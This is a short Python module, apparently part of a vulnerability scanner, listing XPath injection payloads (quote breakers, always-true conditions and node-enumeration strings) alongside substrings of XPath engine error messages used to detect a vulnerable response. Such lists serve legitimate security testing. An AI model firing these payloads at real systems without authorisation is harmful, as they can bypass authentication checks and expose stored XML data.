"""XPath injection payloads and error signatures."""

PAYLOADS = [
    "'",
    "\"",
    "' or '1'='1",
    "' or ''='",
    "'] | //* | //*['",
    "' and count(/*)=1 and '1'='1",
    "x' or name()='username' or 'x'='y",
    "') or ('1'='1",
    "*",
    "count(//*)",
]

# Substrings that indicate an XPath engine error (case-insensitive match).
ERROR_SIGNATURES = [
    "xpathexception",
    "xpath error",
    "xpatheval",
    "xmlxpatheval",
    "expression must evaluate to a node-set",
    "simplexmlelement",
    "warning: xpath",
    "runtime error: xpath",
    "unclosed token",
    "invalid expression",
    "sablotron",
    "xpath syntax error",
    "msxml",
]
